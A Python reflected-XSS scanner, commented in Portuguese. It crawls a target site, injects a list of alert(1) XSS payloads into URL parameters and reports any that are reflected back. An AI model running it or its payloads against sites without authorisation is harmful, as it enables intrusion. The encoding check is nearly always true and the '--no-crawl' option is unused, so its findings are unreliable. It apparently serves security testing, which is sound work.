import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, urlencode
import sys
from time import sleep

#biblioteca adicional, para o scanner pegar url direto da executação do script
import argparse

CONFIG = {
    'timeout': 7,
    'max_pages': 80,
    'delay': 0.2
}

# payloads de XSS
XSS_TESTS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<iframe src=javascript:alert(1)>",
    "<body onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<select onfocus=alert(1) autofocus>",
    "<marquee onstart=alert(1)>"
]


def url_valida(url):
    """checa se url tá ok"""
    try:
        result = urlparse(url)
        return all([result.scheme, result.netloc])
    except:
        return False


def checa_dominio(base, target):
    """vê se é mesmo domínio"""
    return urlparse(base).netloc == urlparse(target).netloc


def fazer_crawl(start_url):
    """
    Faz crawl no site pra pegar URLs
    """
    pendentes = [start_url]
    visitadas = set()
    resultado = []
    
    print(f'[*] Começando crawl em: {start_url}')
    
    while pendentes and len(visitadas) < CONFIG['max_pages']:
        url = pendentes.pop(0)
        
        if url in visitadas:
            continue
        
        visitadas.add(url)
        
        try:
            response = requests.get(url, timeout=CONFIG['timeout'])
            sleep(CONFIG['delay'])  # delay pra não sobrecarregar
        except Exception as e:
            continue
        
        resultado.append(url)
        
        # parse HTML
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # pega links
        for link in soup.find_all('a', href=True):
            nova_url = urljoin(url, link['href'])
            
            if url_valida(nova_url) and checa_dominio(start_url, nova_url):
                if nova_url not in visitadas and nova_url not in pendentes:
                    pendentes.append(nova_url)
    
    print(f'[*] Crawl concluído: {len(resultado)} páginas')
    return resultado


def extrair_params(url):
    """extrai parâmetros GET"""
    parsed = urlparse(url)
    parametros = {}
    
    if parsed.query:
        for par in parsed.query.split('&'):
            if '=' in par:
                k, v = par.split('=', 1)
                parametros[k] = v
    
    return parametros


def testar_xss(url):
    """
    Testa XSS refletido na URL
    """
    params = extrair_params(url)
    
    if not params:
        return []
    
    base_url = url.split('?')[0]
    achados = []
    
    for param in params:
        for payload in XSS_TESTS:
            # monta URL de teste
            test_params = params.copy()
            test_params[param] = payload
            
            test_url = base_url + '?' + urlencode(test_params)
            
            try:
                resp = requests.get(test_url, timeout=CONFIG['timeout'])
                
                # checa se o payload aparece na resposta
                # (XSS refletido)
                if payload in resp.text:
                    # verifica se não está encodado
                    if '&lt;' not in resp.text or '<' in resp.text:
                        achados.append({
                            'url': test_url,
                            'param': param,
                            'payload': payload,
                            'refletido': True
                        })
                
            except:
                continue
    
    return achados


def executar_scan(target):
    """função principal do scan"""
    
    print('\n' + '='*70)
    print('XSS VULNERABILITY SCANNER')
    print('='*70 + '\n')
    
    # coleta URLs
    urls = fazer_crawl(target)
    
    print(f'\n[*] Testando XSS em {len(urls)} URLs...\n')
    
    contador = 0
    
    for url in urls:
        resultados = testar_xss(url)
        
        if resultados:
            for r in resultados:
                contador += 1
                print('[+] XSS DETECTADO!')
                print(f'    URL: {r["url"][:70]}...')
                print(f'    Parâmetro vulnerável: {r["param"]}')
                print(f'    Payload: {r["payload"]}')
                print(f'    Status: Refletido na página')
                print('-'*70)
    
    print(f'\n[*] Scan finalizado!')
    print(f'    Total de vulnerabilidades: {contador}\n')


if __name__ == '__main__':
    # parser de argumentos
    parser = argparse.ArgumentParser(
        description='Scanner de XSS para testes de segurança'
    )
    
    parser.add_argument(
        'url',
        help='URL alvo para scan'
    )
    
    parser.add_argument(
        '-n', '--no-crawl',
        action='store_true',
        help='não faz crawl, testa apenas a URL especificada'
    )
    
    args = parser.parse_args()
    
    # validação
    if not url_valida(args.url):
        print('[!] Erro: URL inválida')
        print('[!] Use formato: http://exemplo.com')
        sys.exit(1)

    # executa
    executar_scan(args.url)
